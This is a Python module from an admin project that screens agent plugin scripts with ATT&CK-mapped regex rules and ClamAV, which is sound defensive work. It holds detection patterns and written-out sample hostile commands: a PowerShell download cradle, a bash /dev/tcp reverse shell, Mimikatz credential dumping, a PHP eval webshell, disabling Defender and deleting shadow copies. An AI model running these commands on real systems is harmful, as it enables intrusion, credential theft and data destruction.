# Copyright (C) 2026 Vagner Fonseca / Synapse Admin Project.
# SPDX-License-Identifier: AGPL-3.0-only; see LICENSE for the full text.

"""Defensive pre-delivery screening for remote agent scripts.

The built-in indicators are original, bounded textual heuristics informed by
public MITRE ATT&CK descriptions. They are not copied YARA/ClamAV signatures,
are not a complete malware verdict, and must never be presented as proof that a
non-matching script is safe. Submitted code is scanned as bytes/text only and
is never executed on the server.

Author: Vagner Fonseca. Improvements and tests with help from Manus AI.
License: GNU AGPL-3.0; see the project LICENSE file.
"""
from __future__ import annotations

import hashlib
import json
import os
import re
import shutil
import subprocess
import tempfile
from typing import Any

from server_time import server_now_iso

# Exact regexes are deliberately small and static; no untrusted script controls
# their construction. Keep each rule specific enough to limit false positives.
BUILTIN_SCRIPT_SCAN_RULES: tuple[dict[str, str], ...] = (
    {
        "rule_key": "synapse.ps.download-cradle-exec",
        "pattern": r"(?is)(?:invoke-expression|\biex\b).{0,240}(?:downloadstring|downloadfile|webclient).{0,240}|(?:downloadstring|downloadfile|webclient).{0,240}(?:invoke-expression|\biex\b)",
        "description": "PowerShell combina obtenção de conteúdo remoto com execução dinâmica (padrão download-cradle).",
        "source_name": "Regra original Synapse · ATT&CK T1059.001/T1105",
        "source_url": "https://attack.mitre.org/techniques/T1059/001/",
        "source_license": "Regra heurística original Synapse; referência ATT&CK, sem texto de regra de terceiros incorporado.",
        "severity": "high",
    },
    {
        "rule_key": "synapse.ps.encoded-command",
        "pattern": r"(?is)\b(?:powershell|pwsh)(?:\.exe)?\b[^\r\n]{0,120}\s-(?:e|enc|encodedcommand)\b",
        "description": "Invocação de PowerShell com comando codificado, frequentemente usada para ocultar payloads.",
        "source_name": "Regra original Synapse · ATT&CK T1027/T1059.001",
        "source_url": "https://attack.mitre.org/techniques/T1027/",
        "source_license": "Regra heurística original Synapse; referência ATT&CK, sem texto de regra de terceiros incorporado.",
        "severity": "high",
    },
    {
        "rule_key": "synapse.shell.reverse-tcp",
        "pattern": r"(?is)(?:/dev/tcp/\S+|\bnc(?:at)?\b[^\r\n]{0,120}\s-e\s*/bin/(?:ba)?sh|\bbash\s+-i\b[^\r\n]{0,160}(?:/dev/tcp|\bnc\b))",
        "description": "Padrão de shell interativo conectado a socket/TCP ou netcat com execução de shell.",
        "source_name": "Regra original Synapse · ATT&CK T1059.004/T1095",
        "source_url": "https://attack.mitre.org/techniques/T1059/004/",
        "source_license": "Regra heurística original Synapse; referência ATT&CK, sem texto de regra de terceiros incorporado.",
        "severity": "high",
    },
    {
        "rule_key": "synapse.python.reverse-shell",
        "pattern": r"(?is)socket\.socket\s*\([^)]*\).{0,300}(?:subprocess\.(?:Popen|call|run)|os\.dup2).{0,240}(?:/bin/(?:ba)?sh|cmd\.exe)",
        "description": "Código Python combina socket, redirecionamento de descritores ou subprocesso e shell do sistema.",
        "source_name": "Regra original Synapse · ATT&CK T1059/T1095",
        "source_url": "https://attack.mitre.org/techniques/T1095/",
        "source_license": "Regra heurística original Synapse; referência ATT&CK, sem texto de regra de terceiros incorporado.",
        "severity": "high",
    },
    {
        "rule_key": "synapse.credential-dump-mimikatz",
        "pattern": r"(?is)\b(?:sekurlsa::logonpasswords|lsadump::sam|mimikatz.{0,160}(?:sekurlsa|lsadump))\b",
        "description": "Comando/indicador associado à extração de credenciais do Windows (Mimikatz/LSASS).",
        "source_name": "Regra original Synapse · ATT&CK T1003",
        "source_url": "https://attack.mitre.org/techniques/T1003/",
        "source_license": "Regra heurística original Synapse; referência ATT&CK, sem texto de regra de terceiros incorporado.",
        "severity": "high",
    },
    {
        "rule_key": "synapse.php.webshell-eval",
        "pattern": r"(?is)\b(?:eval|assert)\s*\(\s*(?:base64_decode|gzinflate|str_rot13)\s*\(\s*\$_(?:POST|GET|REQUEST)",
        "description": "Padrão de webshell PHP com execução de conteúdo codificado recebido por requisição.",
        "source_name": "Regra original Synapse · ATT&CK T1505.003",
        "source_url": "https://attack.mitre.org/techniques/T1505/003/",
        "source_license": "Regra heurística original Synapse; referência ATT&CK, sem texto de regra de terceiros incorporado.",
        "severity": "high",
    },
    {
        "rule_key": "synapse.defense-disable-defender",
        "pattern": r"(?is)\bset-mppreference\b.{0,240}\s+-disable(?:realtimemonitoring|ioavprotection|behavioralmonitoring)\b",
        "description": "Script tenta desabilitar proteções em tempo real do Microsoft Defender.",
        "source_name": "Regra original Synapse · ATT&CK T1562.001",
        "source_url": "https://attack.mitre.org/techniques/T1562/001/",
        "source_license": "Regra heurística original Synapse; referência ATT&CK, sem texto de regra de terceiros incorporado.",
        "severity": "high",
    },
    {
        "rule_key": "synapse.ransomware-shadow-delete",
        "pattern": r"(?is)\bvssadmin(?:\.exe)?\s+delete\s+shadows\b.{0,120}\s+(?:/all|/quiet)\b|\bwmic\b.{0,100}\bshadowcopy\b.{0,100}\bdelete\b",
        "description": "Comando para apagar cópias de sombra do Windows, ação comum em preparação de ransomware.",
        "source_name": "Regra original Synapse · ATT&CK T1490",
        "source_url": "https://attack.mitre.org/techniques/T1490/",
        "source_license": "Regra heurística original Synapse; referência ATT&CK, sem texto de regra de terceiros incorporado.",
        "severity": "high",
    },
)


def _record_scan_row(
    conn: Any,
    *,
    plugin_id: int | None,
    plugin_name: str,
    script_sha256: str,
    phase: str,
    result: str,
    rule_key: str,
    description: str,
    source_url: str,
    engine: str,
    actor_username: str,
) -> None:
    now = server_now_iso()
    conn.execute(
        """INSERT INTO agent_plugin_scan_events
               (plugin_id, plugin_name, script_sha256, phase, result, rule_key,
                description, source_url, engine, actor_username, first_seen_at, last_seen_at, occurrences)
           VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,1)
           ON CONFLICT (script_sha256, phase, result, rule_key) DO UPDATE SET
             plugin_id=excluded.plugin_id, plugin_name=excluded.plugin_name,
             description=excluded.description, source_url=excluded.source_url,
             engine=excluded.engine, actor_username=excluded.actor_username,
             last_seen_at=excluded.last_seen_at,
             occurrences=agent_plugin_scan_events.occurrences+1""",
        (
            plugin_id, str(plugin_name or "")[:100], script_sha256, phase[:24], result,
            rule_key[:120], description[:500], source_url[:500], engine[:80],
            str(actor_username or "")[:100], now, now,
        ),
    )


def _clamav_result(content: bytes, filename: str) -> tuple[str, str, str]:
    """Return (state, detail, engine); never execute scanned content."""
    binary = shutil.which("clamscan")
    if not binary:
        return "unavailable", "", "ClamAV indisponível; regras estáticas locais aplicadas"
    suffix = os.path.splitext(str(filename or "plugin.txt"))[1][:16] or ".txt"
    path = ""
    try:
        with tempfile.NamedTemporaryFile(prefix="synapse-plugin-scan-", suffix=suffix, delete=False) as staged:
            os.chmod(staged.name, 0o600)
            staged.write(content)
            path = staged.name
        proc = subprocess.run(
            [binary, "--no-summary", "--stdout", path],
            capture_output=True,
            text=True,
            timeout=12,
            check=False,
            env={"PATH": os.path.dirname(binary) + ":/usr/bin:/bin", "LC_ALL": "C"},
        )
        output = " ".join(((proc.stdout or "") + " " + (proc.stderr or "")).split())[:500]
        if proc.returncode == 0:
            return "clean", output, "ClamAV"
        if proc.returncode == 1 and "FOUND" in output.upper():
            return "infected", output, "ClamAV"
        return "error", output or f"ClamAV exit {proc.returncode}", "ClamAV"
    except (OSError, subprocess.TimeoutExpired) as exc:
        return "error", f"ClamAV indisponível/timeout ({exc.__class__.__name__})", "ClamAV"
    finally:
        if path:
            try:
                os.unlink(path)
            except OSError:
                pass


def scan_agent_plugin_content(
    conn: Any,
    script_content: str | bytes,
    *,
    plugin_id: int | None = None,
    plugin_name: str = "",
    filename: str = "plugin.txt",
    phase: str = "delivery",
    actor_username: str = "",
    persist: bool = True,
) -> dict[str, Any]:
    """Screen bytes against DB-backed patterns and optional ClamAV; never execute code.

    Detection or scanner errors are both blocking outcomes. The caller must commit
    this connection for persistent admin reporting. Clean scans are recorded too.
    """
    if isinstance(script_content, bytes):
        content = script_content
        text = content.decode("utf-8", errors="replace")
    else:
        text = str(script_content or "")
        content = text.encode("utf-8", errors="replace")
    digest = hashlib.sha256(content).hexdigest()
    if len(content) > 256 * 1024:
        result = {"ok": False, "sha256": digest, "matches": [], "error": "Script excede o limite do scanner (256 KiB).", "engine": "Synapse static"}
        if persist:
            _record_scan_row(conn, plugin_id=plugin_id, plugin_name=plugin_name, script_sha256=digest, phase=phase, result="error", rule_key="scanner:size-limit", description=result["error"], source_url="", engine="Synapse static", actor_username=actor_username)
        return result

    rules = conn.execute(
        "SELECT rule_key,pattern,description,source_url FROM agent_plugin_scan_rules WHERE enabled=1 ORDER BY rule_key"
    ).fetchall()
    matches: list[dict[str, str]] = []
    try:
        for rule in rules:
            key = str(rule["rule_key"])
            pattern = str(rule["pattern"] or "")
            if not pattern or len(pattern) > 2048:
                raise ValueError(f"Regra de scanner inválida: {key}")
            if re.search(pattern, text, flags=re.IGNORECASE | re.MULTILINE):
                matches.append({
                    "rule_key": key,
                    "description": str(rule["description"] or "Indicador estático detectado")[:500],
                    "source_url": str(rule["source_url"] or "")[:500],
                    "engine": "Synapse static",
                })
    except (re.error, ValueError) as exc:
        error = f"Falha ao avaliar catálogo de regras ({exc.__class__.__name__}); envio bloqueado por segurança."
        if persist:
            _record_scan_row(conn, plugin_id=plugin_id, plugin_name=plugin_name, script_sha256=digest, phase=phase, result="error", rule_key="scanner:rule-error", description=error, source_url="", engine="Synapse static", actor_username=actor_username)
        return {"ok": False, "sha256": digest, "matches": [], "error": error, "engine": "Synapse static"}

    clam_state, clam_detail, clam_engine = _clamav_result(content, filename)
    if clam_state == "infected":
        matches.append({"rule_key": "clamav:known-signature", "description": clam_detail or "ClamAV detectou assinatura conhecida.", "source_url": "https://docs.clamav.net/manual/Signatures.html", "engine": "ClamAV"})
    elif clam_state == "error":
        matches.append({"rule_key": "clamav:scan-error", "description": clam_detail or "ClamAV não conseguiu completar a análise; envio bloqueado.", "source_url": "https://docs.clamav.net/manual/Usage/Scanning.html", "engine": "ClamAV"})
    engine = "Synapse static + " + clam_engine
    if matches:
        for match in matches:
            if persist:
                _record_scan_row(conn, plugin_id=plugin_id, plugin_name=plugin_name, script_sha256=digest, phase=phase, result="blocked", rule_key=match["rule_key"], description=match["description"], source_url=match["source_url"], engine=match["engine"], actor_username=actor_username)
        return {"ok": False, "sha256": digest, "matches": matches, "error": "Correspondência conhecida ou erro de scanner; envio do plugin bloqueado.", "engine": engine}

    # Agent delivery rechecks are frequent. A clean row is already recorded at
    # save/activation; avoid a PostgreSQL UPDATE for every normal poll cycle.
    if persist and phase != "delivery":
        _record_scan_row(conn, plugin_id=plugin_id, plugin_name=plugin_name, script_sha256=digest, phase=phase, result="clean", rule_key="", description="Nenhuma correspondência nas regras configuradas; resultado não comprova segurança.", source_url="", engine=engine, actor_username=actor_username)
    return {"ok": True, "sha256": digest, "matches": [], "error": "", "engine": engine, "clamav": clam_state}


def list_agent_plugin_scan_events(conn: Any, limit: int = 100) -> list[dict[str, Any]]:
    count = max(1, min(500, int(limit or 100)))
    rows = conn.execute(
        """SELECT id,plugin_id,plugin_name,script_sha256,phase,result,rule_key,
                  description,source_url,engine,actor_username,first_seen_at,last_seen_at,occurrences
           FROM agent_plugin_scan_events
           WHERE result <> 'clean'
           ORDER BY last_seen_at DESC,id DESC LIMIT %s""",
        (count,),
    ).fetchall()
    return [dict(row) for row in rows]


# Compact, non-runnable indicator fragments retained beside each signature so
# administrators can see what class of code is matched in the DB catalog.
BUILTIN_CODE_INDICATORS = {
    "synapse.ps.download-cradle-exec": "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/payload')",
    "synapse.ps.encoded-command": "powershell.exe -EncodedCommand <conteudo-base64>  # exemplo indicativo",
    "synapse.shell.reverse-tcp": "bash -i >& /dev/tcp/203.0.113.10/4444 0>&1  # endereço reservado para documentação",
    "synapse.python.reverse-shell": "socket.socket(...); subprocess.Popen(['/bin/sh', ...])  # fragmento indicativo, incompleto",
    "synapse.credential-dump-mimikatz": "sekurlsa::logonpasswords  # comando/indicador associado a roubo de credenciais",
    "synapse.php.webshell-eval": "eval(base64_decode($_POST['cmd']))  # fragmento indicativo, não é um webshell completo",
    "synapse.defense-disable-defender": "Set-MpPreference -DisableRealtimeMonitoring $true",
    "synapse.ransomware-shadow-delete": "vssadmin.exe delete shadows /all /quiet",
}
for _rule in BUILTIN_SCRIPT_SCAN_RULES:
    _rule["sample_code"] = BUILTIN_CODE_INDICATORS.get(_rule["rule_key"], "")
